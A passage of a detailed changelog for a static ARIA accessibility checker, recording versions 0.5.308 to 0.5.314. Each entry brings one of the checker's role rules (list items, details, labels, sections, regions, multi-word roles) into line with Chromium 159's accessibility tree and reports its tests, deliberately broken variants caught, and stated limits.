`aria-v16`; a `role="none"` list left alone; the three messages word for word; the rule's name;
the real site's answer. Deliberate breaks of the fix: **9 of 9 caught** (the old list test, the
`aria-v16` clause dropped, `directory` not read as `list`, either half of the parent test dropped,
`<template>` refused, `aria-owns` ignored, the old `<li>` test, the rule's name).

**The real site** gives the same answer: 12 pass, 17 notes (the homepage carousel's six
`role="group"` slides are still noted, since Chromium reads them as groups, not list items).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked.
None of the recorded pages uses `aria-owns` (the rule follows it through `chromium_role`, but an
`<li>` an `aria-owns` moves is still checked against its parent in the page). A list whose
`role="none"` focus or a name undoes is a list to Chromium whose `<li>` are dropped, so a screen
reader may announce it empty; neither this rule nor `aria-v16` says so (recorded, not yet
reported). `<dt>`/`<dd>` in a `<dl>` aren't part of this rule.

### An `<li>` is read the way Chromium reads it (0.5.314, `aria-v16`)

Tested in software, and every element checked against Chromium's own accessibility tree; no
screen reader. A code audit pass on a very common pattern: a menu, menu bar or tab list built
from a list (`<ul role="menu"><li><a role="menuitem">`). axe-core gives every `<li>` the role
`listitem` unless its list is `role="none"`/`"presentation"`, so it fails that pattern, and so
did this checker. Chromium 159's tree doesn't.

- **What Chromium does** (probed, then recorded): it keeps an `<li>` a list item only when its
  parent `<ul>`, `<ol>` or `<menu>` has **no role attribute, an empty one, or one written exactly
  `list` or `directory`**. Any other role attribute (`menu`, `tablist`, `tree`, `none` even when
  focus or a name undoes it, and also `LIST`, `List`, `" list"`, `"list "`, `"list foo"`, `" "`
  or `"foo"`, which Chromium still reads as a list) makes Chromium mark the `<li>` ignored. The
  `<li>`'s own `tabindex`, `aria-label`, `title` or other global attributes don't bring it back;
  a role word of its own Chromium takes (`listitem`, `tab`, `group`, `generic`, ...) does. Only
  an `<li>` right inside the list is affected (not one inside a `<div>` in it, not one in a
  `role="tablist"` `<div>`, not one taken in by `aria-owns`). Blink's source for this wasn't
  read: the rule is what the recorded tree shows.
- On 0.5.313 (the real checker, small pages) `<ul role="menu"><li><a role="menuitem">` and the
  same for a tab list or menu bar got **two false messages**: "may only hold ... items, but holds
  `<li>` (role "listitem"); screen readers lose count of the items" and "role="menuitem" must sit
  inside "menu" ...".

Now `app/aria_check.py` (`aria-v16`, standard library only): `li_dropped` says when Chromium drops
an `<li>`, and the role an `<li>` inherits (`_inherited`) is `none` then, so the list's items are
the menu items or tabs inside it. A tree item or option inside such an `<li>` still gets
`aria-v9`'s "plain text" message (Chromium reads it as `generic`: its item check stops at the
`<li>`). A new message, `dropped_items_problem`, names a `<ul>`, `<ol>` or `<menu>` that is still
a list to Chromium but whose role isn't written exactly `list` (`role="LIST"`, `"list "`, ...): it
says Chromium drops its `<li>` and a screen reader announces a list with nothing in it, and
replaces the vaguer "announces it empty" there. The real site has no `<ul>`, `<ol>` or `<menu>`
with a role, so `a11y_check` gives the same answer.

**Checked against Chromium:** new `tests/make_list_item_roles_chromium.py` writes 325 pages (25
by hand, 300 from a fixed seed: one to three lists of the three tags with one of 32 role
attributes (or none) and sometimes focus or a name, each holding one to three `<li>` with zero or
one of 7 attributes and sometimes one of 16 roles, holding text or an item of the list's kind) and
records 2,658 elements in Chromium 159 in about 5 seconds; twice gave the same file byte for byte
(`tests/list_item_roles_chromium.json`). The checker gives **every one of the 2,358 recorded
elements (lists, list items, the items in them, one wrapper) Chromium's role**; 0.5.313's rule gets **553 of the 1,283 `<li>`**
wrong.

**Proof:** `tests/test_aria_list_item_roles.py`, 75 tests: the record is what the maker writes,
answered in full, parsed the same; every recorded element's role is Chromium's, 0.5.313's rule
(kept in the test) getting 553 wrong; every `<li>` with no role is ignored exactly when
`li_dropped` says so (351) and a list item otherwise (88); focus or attributes on the `<li>`
don't bring it back; 21 `li_dropped` cases; 10 cases of the `<li>`'s own role deciding first;
menus, tab lists, menu bars and toolbars built from lists passing, and 0.5.313's two false
messages for them; tree items and options there still plain text; `role="none"` on each `<li>`
still passing; a menu of plain `<li>` still empty; the new message for 9 spellings, once, in
place of "announces it empty"; 10 lists that get no such message; only the `<li>` that lose their
role counted; `--help`. `tests/test_aria_tree.py` changed on purpose: `<ul role="none"
aria-label="a"><li>` is no list item now (recorded), and the axe-core comparison names the one
recorded menu (`t2038`) where axe-core's list item and Chromium differ. Deliberate breaks of the
fix: **13 of 13 caught** (the rule off, any case, spaces trimmed, `directory` dropped, `<menu>`
dropped, an empty role dropping items, any ancestor list, the message on `role="none"`, the empty
message kept beside it, an `<li>` with its own role counted, a hidden `<li>` counted, the wrong
inherited role, `--help` without `aria-v16`).

**Not checked (honest limits):** Blink's source for the rule wasn't read (a fetch of Chromium's
source needed an approval nobody was there to give, so the recorded tree stands in for it); no
screen reader was run; Firefox and Safari weren't asked. `<dt>`/`<dd>` in a `<dl>` with a role
weren't probed and keep axe-core's rule. An `<li>` Chromium keeps a list item inside a
`role="tablist"` `<div>` still counts as a stray child of the tab list, though Chromium's count
walks through `kListItem` (`ax_node.cc`, read in 0.5.312); not recorded with items inside.
`IsEmbeddedGroup()` is still unread. `a11y_check`'s own list rule (which lowercases the role) is
unchanged.

### A `<details>` is looked through when a list's items are counted (0.5.313, `aria-v15`)

Tested in software, and every container checked against Chromium's own accessibility tree; no
screen reader. A limit 0.5.312 wrote down ("a `<details>` (a `group` to this checker) in a tab
list keeps axe-core's rule"). `ax_node.cc`'s `AXNode::IsIgnoredContainerForOrderedSet()`, read
verbatim on Chromium's main branch, names `kDetails`; both the count of a set's items and
`AXNode::GetOrderedSet()` (how an item finds its set) walk past every node on that list.

- **Is a `<details>` really `kDetails`?** The DevTools protocol's `role` says `group` for a
  `<details>` and for a real `role="group"` alike, so the role alone can't tell. Its
  `chromeRole` (Chromium's raw role number) can: a bare `<details>` is **34**, a
  `<div role="group">` and a `<fieldset>` **93**, a `<dialog>` 35, a `<summary>`
  (`DisclosureTriangle`) 37. Chromium's role list is alphabetical (`kDetails`, `kDialog`, ...,
  `kDisclosureTriangle`), so 34 is `kDetails`. A `role="foo"`, an unnamed `role="region"` and a
  `role="none"` undone by focus keep 34; `role="group"`, `"group foo"` and `"foo group"` give 93.
  (Blink's own source for the `<details>` mapping couldn't be fetched this session.)
- On 0.5.312 (the real checker, small pages) a tab list holding tabs in a `<details open>` got
  **two false messages**: "holds `<details>` (role "group"); **screen readers lose count of the
  items**" and "role="tab" **must sit inside "tablist"**". Menus, list boxes and trees take a
  `group` as an item, so axe-core's rule already looked through it there.

Now `app/aria_check.py` (`aria-v15`): `_chromium_details` is true for a `<details>` the checker
reads as `group` whose own role attribute doesn't say `group`. With Chromium's tree,
`_owned_roles` looks through it (whatever attributes or focus it has) and `_missing_context` (the
parent walk) goes past it. Its `<summary>` still counts as a child (Chromium stops at a
`DisclosureTriangle`). A list item, option or tree item inside a `<details>` is plain text to
Chromium (recorded: `generic`; `aria-v9`'s item check stops there), so a list item there now gets
the "plain text" message instead of "must sit inside "list"". The walks without Chromium's tree
are unchanged. The real site has 30 `<details>`, none inside a role that needs items, so
`a11y_check` gives the same answer (12 pass, 17 notes).

**Checked against Chromium:** `tests/make_wrapper_attrs_chromium.py` first opens a page with a
bare `<details>` and a `<div role="group">`, takes the `<details>`'s raw role number (refusing to
go on if the two match), records that role as `"Details"` and walks through it (`THROUGH`); 14
new hand-written `<details>` pages (41 by hand, 400 from the same seed). Re-recorded,
`tests/wrapper_attrs_chromium.json` holds 441 pages and 4,852 elements, twice byte for byte, and
Chromium's answers for every earlier page are unchanged. The checker finds Chromium's children
for **837 of the 864** containers, all 14 `<details>` containers among them; the other 27 are
the same `<em>`/`<code>`/`<strong>`/`<p>` ones (axe-core's rule kept on purpose). With 0.5.312's
rule 35 are wrong (8 of them `<details>`), with 0.5.311's 81, with 0.5.310's 512.

**Proof:** `tests/test_aria_details_wrappers.py`, 49 tests: the recorded raw role (34); the 14
pages are the ones added; every recorded `<details>` is `Details` exactly when
`_chromium_details` says so (12) and `group` otherwise (2); a `<summary>` is a
`DisclosureTriangle` the count stops at; every `<details>` container right, 0.5.312's rule (kept
in the test) getting 8 of them and 35 in all wrong; the maker's `_role` and `_elements` on
hand-built protocol nodes; 9 attributes on a `<details>` in a tab list; the two 0.5.312 false
messages; menus passing either way; four passed-over roles; three `group` roles and a named
region still stopping the walk; the summary still a child, open or closed; a button inside named
by itself; list items, options and tree items still plain text; a `<details>` in a focusable
label holding a flagged wrapper; a tab in a `<details>` with no tab list still told to sit inside
one; both walks unchanged without Chromium's tree; `<fieldset>`/`<optgroup>` not `<details>`;
`--help`; the real site the same under both rules. `tests/test_aria_wrapper_attrs.py` and
`tests/test_aria_label_wrappers.py` changed with the record (441 pages, 864 containers; their
old-rule fixtures switch the new rule off too). Deliberate breaks of the fix: **9 of 9 caught**
(the rule off, the `group` attribute ignored, any tag read as `group`, any role on a `<details>`,
either walk's clause dropped, either walk used without Chromium's tree, `--help` without
`aria-v15`).

**Not checked (honest limits):** Chromium's set count itself still isn't exposed by the DevTools
protocol (the source shows the walk; the record shows the roles); no screen reader was run;
Firefox and Safari weren't asked. Blink's `<details>`-to-`kDetails` line wasn't read (the raw
role numbers stand in for it). `IsIgnoredContainerForOrderedSet()` also holds
`IsEmbeddedGroup()`, which (read only in a summary, not verbatim) is a `kGroup` right under a
set: a `role="group"` directly in a tab list may be walked through by Chromium too; not recorded,
so axe-core's rule stays. Chromium's `SetRoleMatchesItemRole()` counts a `<summary>` as an item
of any set, so the "lose count" wording is loose for a stray `<summary>`. `cell`, `row` and
`listitem` wrappers still aren't recorded with items inside them. `draggable="true"` and shadow
DOM are still out.

### A `<label>` is looked through when a list's items are counted (0.5.312, `aria-v14`)

Tested in software, and every container checked against Chromium's own accessibility tree; no
screen reader. A limit 0.5.311 wrote down ("tags with their own Chromium role keep axe-core's
rule"), checked against Chromium's source before anything was changed. `ax_node.cc`'s
`AXNode::IsIgnoredContainerForOrderedSet()`, the list of nodes Chromium's count of a set's items
walks down through, holds `kLabelText` beside `kGenericContainer` (and `kCell`, `kRow`,
`kListItem`, `kDetails`, ...). Chromium's tree calls a `<label>` `LabelText`, so:

- A `<label tabindex="0">`, `<label aria-busy="false">` or a `<label>` with any other global
  attribute **around the tabs of a tab list, the items of a menu or a tree** is walked through:
  Chromium counts the items inside it.
- On 0.5.311 (the real checker, small pages) such a label was a child "(no role)" and the set
  got a false "**screen readers lose count of the items**". The `aria-v13` record had made the
  same mistake: its "context" stopped at the first role other than `generic`/`none`, so a
  `LabelText` looked like an item of its own.
- Probed in Chromium 159 with `tabindex="0"` inside a tab list, 16 other tags (`<legend>`,
  `<mark>`, `<time>`, `<abbr>`, `<ins>`, `<del>`, `<s>`, `<em>`, `<code>`, `<strong>`, `<p>`,
  `<dfn>`, `<sub>`, `<sup>`, `<blockquote>`, `<address>`) get roles that list doesn't hold; only
  `<label>` was `LabelText`.

Now `app/aria_check.py` (`aria-v14`): `_counted_through` is `_chromium_generic` plus a
`<label>` the checker gives no role, and `_owned_roles` uses it when it follows Chromium's tree.
A list item or option inside a `<label>` is still plain text to Chromium (`aria-v9`: its item
check stops at a `<label>`), so that message stays and the list still has nothing there. The walk
without Chromium's tree is unchanged. The real site has no `<label>` inside a role that needs
items, so `a11y_check` gives the same answer (12 pass, 17 notes).

**Checked against Chromium:** `tests/make_wrapper_attrs_chromium.py` now walks through
`LabelText` too (`THROUGH`) and has 6 new hand-written label pages (27 by hand, 400 from the same
seed); re-recorded, `tests/wrapper_attrs_chromium.json` holds 427 pages and 4,799 elements in
about 4 seconds, twice byte for byte. Chromium's roles for the 421 earlier pages didn't change;
only 89 contexts moved, every one from a `<label>` to the container above it. The checker now
finds Chromium's children for **823 of the 850** containers; the other 27 all hold an unflagged
`<em>`, `<code>`, `<strong>` or `<p>` (axe-core's rule kept on purpose). With 0.5.311's rule,
73 are wrong; with 0.5.310's, 504.

**Proof:** `tests/test_aria_label_wrappers.py`, 70 tests: every `<label>` the checker gives no
role is `LabelText` or left out in Chromium (67 recorded); the 6 label pages are the ones added;
every recorded context is the nearest element the count stops at; the 0.5.311 rule, kept in the
test, getting 73 wrong and the new rule leaving only `<em>`/`<code>`/`<strong>`/`<p>`
containers; 10 attributes on a label in a tab list, menu, menu bar and tree; the 0.5.311 false
message; a tab list whose only tabs sit in a focusable label; a list item in a label still plain
text; a label holding a button naming the button; a label with a role of its own still stopping
the walk; 15 tags whose role the count stops at keeping axe-core's rule; axe-core's walk
unchanged; `--help`; the real site reading the same under both rules.
`tests/test_aria_wrapper_attrs.py` changed with the record (427 pages, 850 containers, 27 left,
0.5.310's rule 504 wrong; `<label>` left its list of own-role tags). Deliberate breaks of the
fix: **6 of 6 caught** (the label clause dropped, `<em>` or `<p>` added, the rule used without
Chromium's tree, `--help` without `aria-v14`, `<legend>` added; the last was caught only after
the 15-tag test was added).

**Not checked (honest limits):** Chromium's set count itself still isn't exposed by the DevTools
protocol (the source shows the walk; the record shows the roles); no screen reader was run;
Firefox and Safari weren't asked. The count's other walk-through roles (`cell`, `row`,
`details`, `listitem`, ...) aren't recorded with items inside them: a `<details>` (a `group` to
this checker) in a tab list keeps axe-core's rule. *(0.5.313: now recorded and looked through; see the section
above.)* Tags whose role the count stops at keep
axe-core's rule when unflagged. `draggable="true"` and shadow DOM are still out.

### A list's items are counted through any wrapper Chromium calls generic (0.5.311, `aria-v13`)

Tested in software, and every container checked against Chromium's own accessibility tree; no
screen reader. A limit 0.5.310 wrote down ("the required-children walk still counts an element
with one of axe-core's global attributes as a child"). Read from Chromium's source first
(`ui/accessibility/ax_tree.cc`: `RecursivelyPopulateOrderedSetItemsMap` counts a set's items by
walking down through every child where `AXNode::IsIgnoredContainerForOrderedSet()` is true;
`ax_node.cc`: that holds every ignored node and every `kGenericContainer`, among others), then
recorded in Chromium 159:

- A `<div>`, `<span>`, `<b>`, `<i>`, `<u>`, `<small>`, `<kbd>`, `<pre>`, `<strike>`, an
  unnamed `<section>`, a link with no `href`, a custom element and the rest of `_GENERIC_TAGS`
  are **`generic`** in Chromium's tree **whatever ARIA attributes they have and whether or not
  they take focus**, so the items inside them are counted as the list's items.
- A tag whose `role="none"` Chromium keeps (no focus, none of Chromium's own global attributes)
  is left out of the tree, and looked through the same way.
- Tags Chromium gives a role of its own (`<p>` paragraph, `<em>`, `<strong>`, `<code>`,
  `<label>`, `<mark>`, `<time>`, ...) stop the walk in Chromium.

On 0.5.310 (the real checker, small pages): a `<div role="list">` holding a list item inside a
`<div aria-describedby="x">`, `<div aria-hidden="false">`, `<div tabindex="0">` or any of 21
global attributes tried got a false "may only hold "listitem" items, but holds <div> (no role);
**screen readers lose count of the items**" (Chromium counts the item). Read with 0.5.310's rule,
**490 of the 844** recorded containers held other children than Chromium's.

Now `app/aria_check.py` (`aria-v13`): `_owned_roles`, when it follows Chromium's tree, looks
through an element with no role that `_chromium_generic` says Chromium calls `generic`, even with
a global attribute or focus. Tags Chromium gives a role of its own keep axe-core's rule on
purpose (counted as a child when they have a global attribute or focus, looked through when
not): the messages say "(no role)" for them, and following Chromium there would need the
checker to know Chromium's own roles for those tags. The walk without Chromium's tree (axe-core's
`getOwnedVirtual` way) is unchanged. A wrapper's own problems still get their own message (a
`<div aria-label>` still can't be named). The real site has no flagged wrapper inside a role
that needs items, so `a11y_check` gives the same answer as before (12 pass, 17 notes).

**Checked against Chromium:** `tests/wrapper_attrs_chromium.json` records, for 421 small pages
(21 by hand, 400 from a fixed seed: one to three `list`, `tablist`, `menu`, `listbox` or `tree`
containers holding items of their own kind or another, buttons, text and wrappers of 16 tags with
zero to two of 29 attributes, sometimes a role Chromium passes over, nested up to three deep),
Chromium 159's role and context for each of 4,776 elements, and each element's parent.
`tests/make_wrapper_attrs_chromium.py` rebuilds it in about 3 seconds (twice gave the same file
byte for byte); the tests only read it. The checker now finds Chromium's children for **806 of
the 844** containers; **the other 38 all hold an unflagged `<em>`, `<strong>`, `<code>`,
`<label>` or `<p>`** that axe-core's rule looks through and Chromium doesn't, and a test holds
the list to exactly that. Every element with no role is `generic` in Chromium exactly when
`_chromium_generic` says so.

**Proof:** `tests/test_aria_wrapper_attrs.py`, 60 tests: the record matching the generator; the
parser agreeing with Chromium's DOM; `_chromium_generic` against every recorded element with no
role; every container's children; the 0.5.310 rule, kept in the test, getting 490 wrong; every
attribute the generator draws present in the record; 21 attributes and 12 generic tags on a
wrapper; 7 tags with their own role keeping axe-core's rule; a named `<section>` and a real link
still stopping the walk; a kept and an undone `role="none"`; a wrapper of text, a wrapper of a
button, nested wrappers, a focusable span around a tab; axe-core's walk unchanged without
Chromium's tree; `--help`; the real site reading the same under both rules. Two existing tests
changed their expected message: a `<div aria-owns="btn">` in a list now hands the list the
button it owns, so the message names the button instead of the `<div>`
(`tests/test_aria_owned_roles.py`); and a `<section aria-labelledby="missing">` around a tab is
no longer a stray child of its tab list (`tests/test_aria_section_names.py`). Deliberate breaks of the fix: **11 of 11 caught** (the rule off, `span` or `pre`
missing, `em` added, custom elements dropped, the kept-`none` clause dropped, `none_sticks`
ignored, axe-core's globals for the `none` clause, the rule used without Chromium's tree,
`--help` without `aria-v13`).

**Not checked (honest limits):** Chromium's set count itself (`aria-setsize`/`posinset` as the
platform layer computes them) isn't exposed by the DevTools protocol, so the record proves the
wrapper's role in Chromium's tree and the source proves the count walks through it; no screen
reader was run. Firefox and Safari weren't asked. `draggable="true"` makes a `<div>` a `group`
in Chromium 159 (left out of the record). Tags with their own Chromium role keep axe-core's rule
(above). Shadow DOM isn't modelled. *(0.5.312: a `<label>` was wrongly among those tags; its
`LabelText` is one the count walks through, and the record now says so. See the section above.)*

### A `<section>` is a region the way Chromium decides it (0.5.310, `aria-v12`)

Tested in software, and every `<section>` and `<form>` checked against Chromium's own
accessibility tree; no screen reader. A limit 0.5.309 wrote down ("`<section>` and `<form>` tags
still take axe-core's rule for their own role"). Read from Chromium's source first
(`ax_object.cc`: "Treat a named <section> as role="region"", `IsNameFromAuthorAttribute`;
`ax_node_object.cc`: "Always return kForm for <form> elements. Each platform decides how to
expose named vs unnamed forms"), then recorded in Chromium 159:

- A `<section>` is a **region** exactly when the page wrote it a name by the rule `aria-v11`
  ported for `role="region"`: an `aria-label` holding anything but ASCII whitespace (a no-break
  space counts), a `title` attribute at all (**even `title=""`**), an `aria-labelledby` or the
  misspelled `aria-labeledby` naming at least one id on the page (an `aria-labelledby` naming
  only missing ids is **no** name). Otherwise it's a section with no name (`generic` in
  Chromium's tree, no landmark).
- Unlike `role="region"`, an **`aria-roledescription` doesn't make a `<section>` a region**.
- A `<form>` is `form` in Chromium's tree **named or not**; whether a screen reader then hears
  a form landmark is left to each platform's accessibility layer (HTML-AAM maps only a named
  form to the form landmark).

On 0.5.309 (the real checker, small pages): a `<div role="tablist">`, `role="menu"` or a table
row holding its tab, menu item or cell inside a `<section title="">` **passed** (axe-core reads
that section as no role and looks through it; Chromium reads a region in the way, so the
container doesn't hold its item); a `<section aria-labelledby="missing">` in a tablist was
called `role "region"` in the message (Chromium: no role); and `<section title=""
aria-expanded="true">` got a false "aria-expanded isn't supported on a <section> with no role".
Read with 0.5.309's rule, **130 of the 624** recorded `<section>` elements got another role than
Chromium's: 99 named only by a blank `title`, a label of Unicode spaces or `aria-labeledby` were
read as no role, and 31 named only by missing ids were read as regions.

Now `app/aria_check.py` (`aria-v12`): `implicit_role` reads a `<section>` with
`_chromium_named` (no `aria-roledescription` exception). A `<form>` keeps axe-core's rule (a
form landmark only with a name), on purpose: Chromium's source says the platform decides, and a
static checker can't see the platform layer. The site's two forms (Contribute, Meme Lab) have
no name, so nothing changes for them. The real site's 43 `<section>`s are named the same way by
both rules, so `a11y_check` gives the same answer as before (12 pass, 17 notes).

**Checked against Chromium:** `tests/section_names_chromium.json` records, for 334 small pages
(34 by hand, 300 from a fixed seed: two to four `<section>` and `<form>` elements, some inside
each other or an `<article>`, with no role or a role Chromium passes over to the tag (an
unnamed `region`, a made-up word, `none`), zero to two naming attributes from both sides of the
rule, sometimes focusable), Chromium 159's role for each of 1,531 elements, each element's
parent and its role text as Chromium's DOM holds it. `tests/make_section_names_chromium.py`
rebuilds it in about 2 seconds (twice gave the same file byte for byte); the tests only read
it. The checker now gives **all 624** `<section>` elements the role Chromium gives them. Of the
305 `<form>` elements, 137 agree and **168 differ, every one an unnamed `<form>`** whose role the
tag decides (Chromium's tree says `form`, this checker no landmark); a test holds that list to
exactly that.

**Proof:** `tests/test_aria_section_names.py`, 45 tests: the record matching the generator; the
parser agreeing with Chromium's DOM; every `<section>`'s role; the 0.5.309 rule, kept in the
test, getting 130 wrong (99 one way, 31 the other); every `<form>` difference being an unnamed
form; the record holding at least 15 of each case (blank `title`, `aria-labeledby`, non-ASCII
spaces, ASCII spaces, missing ids, `aria-roledescription`, a role that falls back, a section in
a section); 19 tag cases for `<section>` and 4 for `<form>`; `aria-roledescription` on a
section and on `role="region"`; 6 roles that fall back to the tag; the messages (tablist, menu,
table row, a missing id, `aria-expanded`); `--help`; the real site reading the same under both
rules. Deliberate breaks of the fix: **8 of 8 caught** (axe-core's rule back, `aria-roledescription`
keeping a section, a section always or never a region, a form named by Chromium's rule, a form
always a form, `--help` without `aria-v12`, Python's `strip()` in the name rule).

**Limits:** what a screen reader actually says wasn't observed, and the platform layer that
decides an unnamed form's landmark wasn't recorded; Firefox and Safari weren't asked; only
Chromium 159 was recorded. A list item or tree item inside a `<section title="">` in its list
now gets axe-core's two messages ("may only hold", "must sit inside") instead of `aria-v9`'s
"Chromium reads it as plain text" sentence, the same as a `<div role="region" title="">` in that
spot already did (the `aria-v9` sentence is only added where axe-core's rules are silent). The
required-children walk still counts an element with one of axe-core's global attributes as a
child (axe-core's rule). Shadow DOM isn't modelled.

### What names a region or form, and what undoes `role="none"`, read the way Chromium reads it (0.5.309, `aria-v11`)

Tested in software, and every element's role checked against Chromium's own accessibility
tree; no screen reader. A limit 0.5.308 wrote down ("whether Chromium counts a name from the
element's own text or a `<label>` for the `region`/`form` rule wasn't recorded"). Read from
Chromium's source first (`ax_object.cc`: `DetermineAriaRole`, `IsNameFromAuthorAttribute`,
`IsNameFromAriaAttribute`, `HasAriaLabelledbyElements`, `DoesUndoRolePresentation`), then
recorded in Chromium 159:

- Chromium keeps `region` or `form` when the page wrote a name for the element itself: an
  `aria-label` holding anything but ASCII whitespace (space, tab, line feed, vertical tab, form
  feed, carriage return; a no-break space or an em space **is** a name), a `title` attribute at
  all (**even `title=""`**), an `aria-labelledby` **or the misspelled `aria-labeledby`** naming
  at least one id on the page (even an empty element, or itself). It also keeps them with no
  name at all when the element has an **`aria-roledescription`** attribute (even empty). A
  `<label for>`, the element's own text, `aria-describedby`, `aria-description` and
  `aria-details` don't count, as 0.5.308 assumed.
- `role="none"`/`"presentation"` gives way to the tag's own role for focus or Chromium's own
  list of global attributes. That list leaves out eight that axe-core counts as global
  (`aria-hidden`, `aria-disabled`, `aria-invalid`, `aria-haspopup`, `aria-errormessage`,
  `aria-dropeffect`, `aria-grabbed`, `aria-actions`) and holds `aria-labeledby`.
- And Chromium reads `aria-labeledby` as a name everywhere (a button with
  `aria-labeledby="lbl"` is named "Label text" in its tree), so "screen readers ignore it" was
  the wrong consequence for Chrome users.

On 0.5.308 (the real checker, small pages): `role="region list"` with `title=""` holding a list
item said "Chromium reads it as list" and then, about the item, that it has no list around it
(the two messages contradicted each other); the same with `aria-label="&#160;"` on a form;
`role="region tablist"` named by `aria-labeledby`, or kept by `aria-roledescription`, got a false
"holds no tab, so a screen reader announces it empty" (Chromium reads a region). Read with
0.5.308's rules, **254 of the 936** recorded elements with a role got another role than
Chromium's: 69 named only by an `aria-label` made of characters Python's `strip()` removes and
Chromium keeps (no-break space, em space, ideographic space, U+0085, U+001C to U+001F), 50 only
by a blank or bare `title`, 47 only by `aria-labeledby`, 30 kept only by `aria-roledescription`,
49 with a mix of attributes, and 9 of the 14 `role="none"` pages.

Now `app/aria_check.py` (`aria-v11`):

- `_chromium_named` follows Chromium's rule above, and `_keeps_unnamed` (an
  `aria-roledescription` attribute) keeps a region or form with no name; `role_pick`,
  `none_sticks` and every check that reads a role use them;
- `_conflict` uses `_UNDOES_NONE`, Chromium's list, instead of axe-core's global attributes;
- `aria-labeledby` still fails as a misspelling (it isn't in the ARIA standard), but the message
  says Chromium reads it anyway and other browsers and checkers may not, instead of "screen
  readers ignore it".

The structure checks' other axe-core rules (which children count, `<section>` and `<form>`
tags' own roles) are unchanged. The real site has no element where the old and new rules differ
(the home page's carousel has `aria-roledescription` and an `aria-label`, but no region or form
role to keep), so `a11y_check` gives the same answer as before (12 pass, 17 notes).

**Checked against Chromium:** `tests/region_names_chromium.json` records, for 340 small pages
(40 by hand, 300 from a fixed seed: two to four elements whose role lists `region` or `form`
before or after another word, on `<div>`, `<span>`, `<button>`, a link or an `<li>`, each with
zero to two naming attributes drawn from values on both sides of the rule, sometimes with a
`<label for>`), Chromium 159's role for each of 1,542 elements, each element's parent and its
role text as Chromium's DOM holds it. `tests/make_region_names_chromium.py` rebuilds it in about
3 seconds (twice gave the same file byte for byte); the tests only read it. The checker now
gives **all 936** elements with a role the role Chromium gives them.

**Proof:** `tests/test_aria_region_names.py`, 78 tests: the record matching the generator; the
parser agreeing with Chromium's DOM; every element's role; the 0.5.308 rules, kept in the test,
getting 254 wrong (so the record can tell them apart); the record holding more than 20 of each
case (blank `title`, `aria-labeledby`, non-ASCII spaces, ASCII spaces, `aria-roledescription`,
missing ids); 28 name cases; 11 picks; `aria-roledescription` keeping `form` over `none`;
Chromium's list against axe-core's (each of the eight left out, each of the 18 kept); focus; the
messages; `--help`; the real site reading the same under both rules. Deliberate breaks of the
fix: **12 of 12 caught** (Python's `strip()` for ASCII spaces, a blank title not counting,
`aria-labeledby` dropped from either list, `aria-roledescription` ignored, axe-core's list back,
the vertical tab dropped from the whitespace, the old message, `or` for `and`, every id required,
an extra or a missing attribute in Chromium's list).

**Limits:** what a screen reader actually says wasn't observed; Firefox and Safari weren't
asked (whether they read `aria-labeledby` wasn't checked), and only Chromium 159 was recorded.
Chromium reads an element's own `ElementInternals` ARIA (custom elements from script); a static
checker can't see that. `<section>` and `<form>` tags still take axe-core's rule for their own
role (a name from `aria-label`, `aria-labelledby` or a non-blank `title`); Chromium reports a
`<section>` without a role differently, and that wasn't recorded here. The required-children
walk still counts an element with one of axe-core's global attributes as a child (axe-core's
rule). Shadow DOM isn't modelled.

### A role with several words, read the way Chromium reads it (0.5.308, `aria-v10`, `charref-v1`)

Tested in software, and every element's role checked against Chromium's own accessibility
tree; no screen reader. A limit 0.5.307 wrote down ("a role with fallback words
(`role="listitem button"`) is still read as one word by the older checks"):

- Chromium splits `role` at ASCII whitespace (a vertical tab too; a comma or a no-break space
  doesn't split) and takes the first word it knows, in any case, that fits. It passes over
  made-up words, abstract roles (`widget`, `structure`, ...), axe-core's `text`, a `region` or
  `form` with no name (an `aria-labelledby` naming only ids that aren't on the page is no name),
  and a list item, option or tree item outside its container: then it takes the *next* word, not
  plain text (`role="listitem button"` outside a list is a button). It knows `generic`, which
  axe-core's tables don't, and reads the deprecated `directory` as `list`. `none` with focus or
  a global attribute falls back to the tag's own role, except when Chromium reached `none` by
  passing over an unnamed `region` or `form` (`<button role="form none">` is left out).
- Only the first check (`aria-v1`, "give exactly one") looked past the first word. Every other
  check read the whole attribute as one word, the way axe-core does.
- **Also found:** the page reader (`parse_html`, Python's `HTMLParser`) dropped a numeric
  character reference to a control character or a noncharacter (`&#11;`, `&#1;`, `&#127;`,
  `&#xFFFF;`: 94 code points), which the HTML standard keeps. So `role="tab&#11;button"` was
  one word here and two in a browser, and `id="tip&#1;"` was the id `tip`.

On 0.5.307 (the real checker, a copy of the site, one edit to mine.html at a time), every page
with a several-word role already failed for the "give exactly one" rule, but the other messages
were wrong: **3 false messages** (`role="foo list"`, `role="list foo"` and an unnamed
`role="region list"` each holding a list item got "must sit inside list"; Chromium reads all
three as lists), **4 problems missed** (a `role="foo checkbox"` with no `aria-checked`, an
empty `role="tablist x"`, `aria-checked` on a `role="bogus button"`, a `role="listitem button"`
outside any list), and a misleading "'foo' isn't an ARIA role; screen readers ignore it" where
Chromium simply goes on to the next word. The parser gap changed whole answers: a button whose
`aria-labelledby="tip"` points at `id="tip&#1;"` (no such id in a browser) **passed**, and a
page with ids `tip` and `tip&#1;` (two ids in a browser) **failed** as "used more than once".
Read with 0.5.307's rules, 1,626 of the 2,691 recorded elements with a role got another role than
Chromium's (1,575 with several words; 51 with one: an unnamed `region` or `form`, or `text`), and
333 role texts were read differently.

Now `app/aria_check.py`:

- `role_pick` is the port: the first word Chromium uses (with the owner map, passing over dropped
  items too); `explicit_role` uses it, so every check (parents, children, tables, numbers, a
  `<td>`'s grid) reads the word Chromium reads; `generic` means no role, without the tag's;
- `fallback_after_orphan`: a dropped list item, option or tree item takes the next word Chromium
  takes, and both messages say so (`... (Chromium reads it as "button", the next word in its
  role)`);
- the item check looks for a container with the first word Chromium knows and *no* name rule, as
  Chromium does (`role="region list"` with no name is a list, but its items are dropped);
- `aria-v1` still fails a role with several words, and now says which one Chromium uses and why
  it passed the others (`Chromium reads it as "list", passing over 'foo' (isn't a role it
  knows)`), then checks that word's required and allowed attributes; one-word roles say what
  they said before, except `role="generic"`, now named as a browser-only role instead of "isn't
  an ARIA role".

And `app/a11y_check.py` (`charref-v1`) writes those 94 references out as their character before
parsing (every other reference is left to Python, which decodes it as the standard does). Since
a page can now put ESC and other control codes into what the checker quotes, both checkers print
their findings through `screen.say` (`operator-screen-v1`), like the site checker. The real site
writes no several-word role and no such reference, so `a11y_check` gives the same answer as before
(12 pass, 17 notes).

**Checked against Chromium:** `tests/fallback_roles_chromium.json` records, for 426 small pages
